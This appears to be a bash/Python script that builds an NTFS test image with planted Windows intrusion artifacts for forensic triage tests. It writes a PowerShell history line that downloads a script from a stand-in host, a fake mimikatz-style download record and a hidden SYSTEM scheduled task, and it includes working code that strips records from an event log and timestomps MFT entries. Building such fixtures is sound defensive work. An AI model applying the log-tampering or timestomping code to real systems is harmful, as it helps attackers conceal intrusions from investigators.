#!/usr/bin/env bash
# NTFS image with Windows artifacts for the triage tests (run as root in WSL/Linux).
# Usage: make-test-artifacts.sh <out dir> <seed dir> <sample.evtx>
#   seed dir: SYSTEM, SOFTWARE, SAM, NTUSER.DAT, Amcache.hve, DEFAULT-NTUSER.DAT, Relatorio.pdf.lnk
set -euo pipefail
OUT=${1:?pasta de saída}
SEED=${2:?pasta com as colmeias}
EVTX=${3:?evtx de exemplo}
mkdir -p "$OUT"
IMG="$OUT/artifacts.img"
rm -f "$IMG"
truncate -s 80M "$IMG"
mkntfs -F -f -q -L WINDOWS -c 4096 "$IMG"
MNT=$(mktemp -d)
ntfs-3g "$IMG" "$MNT"
W="$MNT/Windows/System32"
mkdir -p "$W/config" "$W/winevt/Logs" "$W/Tasks/Microsoft" "$W/drivers/etc" "$MNT/Windows/AppCompat/Programs" "$MNT/Windows/Prefetch" \
  "$MNT/Users/ana/AppData/Roaming/Microsoft/Windows/Recent" "$MNT/Users/ana/AppData/Local/Google/Chrome/User Data/Default" \
  "$MNT/Users/ana/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine" "$MNT/Users/Default" "$MNT/\$Recycle.Bin/S-1-5-21-1-2-3-1001" "$MNT/Temp"
cp "$SEED/SYSTEM" "$SEED/SOFTWARE" "$SEED/SAM" "$W/config/"
cp "$SEED/NTUSER.DAT" "$MNT/Users/ana/NTUSER.DAT"
cp "$SEED/DEFAULT-NTUSER.DAT" "$MNT/Users/Default/NTUSER.DAT"
cp "$SEED/Amcache.hve" "$MNT/Windows/AppCompat/Programs/Amcache.hve"
cp "$SEED/Relatorio.pdf.lnk" "$MNT/Users/ana/AppData/Roaming/Microsoft/Windows/Recent/Relatorio.pdf.lnk"
# Application.evtx without one chunk of records: a hole in the record numbering,
# like a log edited to hide some events.
python3 - "$EVTX" "$W/winevt/Logs/Application.evtx" <<'PY'
import struct, sys, zlib
d = bytearray(open(sys.argv[1], "rb").read())
chunks = struct.unpack_from("<H", d, 42)[0]
if chunks > 6:
    at = 4096 + 5 * 65536
    del d[at:at + 65536]
    chunks -= 1
    struct.pack_into("<H", d, 42, chunks)
    struct.pack_into("<Q", d, 16, chunks - 1)
    struct.pack_into("<I", d, 124, zlib.crc32(bytes(d[:120])) & 0xFFFFFFFF)
open(sys.argv[2], "wb").write(d)
PY
printf 'whoami\nInvoke-WebRequest http://198.51.100.7/a.ps1 -OutFile a.ps1\n' > "$MNT/Users/ana/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
printf '127.0.0.1 localhost\n0.0.0.0 update.microsoft.com\n10.20.30.40 intranet.empresa.local\n' > "$W/drivers/etc/hosts"
python3 - "$MNT" <<'PY'
import sqlite3, struct, sys, os
root = sys.argv[1]
# Recycle Bin $I (version 2)
path = "C:\\Users\\ana\\Documents\\planilha-salarios.xlsx"
w = (path + "\0").encode("utf-16-le")
ft = 134_092_000_000_000_000
data = struct.pack("<QQQI", 2, 48213, ft, len(w) // 2) + w
rb = os.path.join(root, "$Recycle.Bin", "S-1-5-21-1-2-3-1001")
open(os.path.join(rb, "$IK3J2Q1.xlsx"), "wb").write(data)
open(os.path.join(rb, "$RK3J2Q1.xlsx"), "wb").write(b"PK\x03\x04" + b"\0" * 1000)
# Scheduled task (UTF-16 with BOM, like Windows writes)
xml = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Date>2026-11-30T22:15:00</Date><Author>EMPRESA\\ana</Author></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden></Settings>
  <Actions Context="Author"><Exec><Command>C:\\Windows\\System32\\rundll32.exe</Command><Arguments>C:\\Users\\Public\\x.dll,Start</Arguments></Exec></Actions>
</Task>"""
open(os.path.join(root, "Windows/System32/Tasks/Microsoft/AtualizacaoSegura"), "wb").write(b"\xff\xfe" + xml.encode("utf-16-le"))
# Chrome History
db = sqlite3.connect(os.path.join(root, "Users/ana/AppData/Local/Google/Chrome/User Data/Default/History"))
db.executescript("""
CREATE TABLE urls(id INTEGER PRIMARY KEY, url LONGVARCHAR, title LONGVARCHAR, visit_count INTEGER, last_visit_time INTEGER);
CREATE TABLE visits(id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER);
CREATE TABLE downloads(id INTEGER PRIMARY KEY, target_path LONGVARCHAR, tab_url LONGVARCHAR, start_time INTEGER, total_bytes INTEGER);
""")
chrome = lambda unix: (unix + 11644473600) * 1000000
db.execute("INSERT INTO urls VALUES(1,'https://mega.nz/file/abc','MEGA',1,?)", (chrome(1764540000),))
db.execute("INSERT INTO visits VALUES(1,1,?)", (chrome(1764540000),))
db.execute("INSERT INTO downloads VALUES(1,'C:\\Users\\ana\\Downloads\\mimi.exe','https://198.51.100.7/mimi.exe',?,1250056)", (chrome(1764540300),))
db.commit(); db.close()
PY
# A log that will be deleted: its chunks stay in free space for carving.
cp "$EVTX" "$MNT/Temp/Security-antigo.evtx"
# Files the artifacts cite: the downloaded tool and the task's DLL are deleted after
# use, the service binary stays with its creation date pushed back (timestomping),
# and a folder of temporary files is wiped at once (a burst of deletions).
mkdir -p "$MNT/Users/ana/Downloads" "$MNT/Users/Public" "$MNT/Users/ana/AppData/Local/Temp/lote"
python3 - "$MNT" <<'PY'
import os, struct, sys
root = sys.argv[1]
def write(rel, size, seed):
    data = b"MZ" + bytes((i * seed + 7) % 251 for i in range(size - 2))
    open(os.path.join(root, rel), "wb").write(data)
write("Users/ana/Downloads/mimi.exe", 120_000, 13)
write("Users/Public/x.dll", 40_000, 17)
write("Users/Public/svc.exe", 60_000, 19)
for i in range(64):
    open(os.path.join(root, f"Users/ana/AppData/Local/Temp/lote/arquivo-{i:02}.tmp"), "wb").write(os.urandom(512))
PY
sync
rm -f "$MNT/Temp/Security-antigo.evtx" "$MNT/Users/ana/Downloads/mimi.exe" "$MNT/Users/Public/x.dll"
rm -rf "$MNT/Users/ana/AppData/Local/Temp/lote"
sync
umount "$MNT"
rmdir "$MNT"
# Timestomping as the tools do it: only $STANDARD_INFORMATION gets the old creation
# date (ntfs-3g would change $FILE_NAME too), so the MFT record is patched directly.
python3 - "$IMG" svc.exe <<'PY'
import struct, sys
img, name = sys.argv[1], sys.argv[2].encode("utf-16-le")
d = bytearray(open(img, "rb").read())
old = 131_976_000_000_000_000  # 2019-03-21 00:00 UTC as FILETIME
done = 0
for at in range(0, len(d) - 1024, 1024):
    # In-use file records only, whose $FILE_NAME is exactly the name.
    if d[at:at + 4] != b"FILE" or not struct.unpack_from("<H", d, at + 22)[0] & 1 or name not in d[at:at + 1024]:
        continue
    attrs, a = {}, at + struct.unpack_from("<H", d, at + 20)[0]
    while a < at + 1024 - 8 and struct.unpack_from("<I", d, a)[0] not in (0xFFFFFFFF, 0):
        kind, size = struct.unpack_from("<II", d, a)
        if d[a + 8] == 0:
            attrs.setdefault(kind, a + struct.unpack_from("<H", d, a + 20)[0])
        a += size
    fn = attrs.get(0x30)
    if fn is None or 0x10 not in attrs or bytes(d[fn + 66:fn + 66 + 2 * d[fn + 64]]) != name:
        continue
    si = attrs[0x10]
    assert (si % 512) < 502, "creation time crosses a sector end"
    struct.pack_into("<Q", d, si, old)
    done += 1
open(img, "r+b").write(d)
assert done == 1, f"{done} registros alterados"
PY
echo "ok: $IMG"
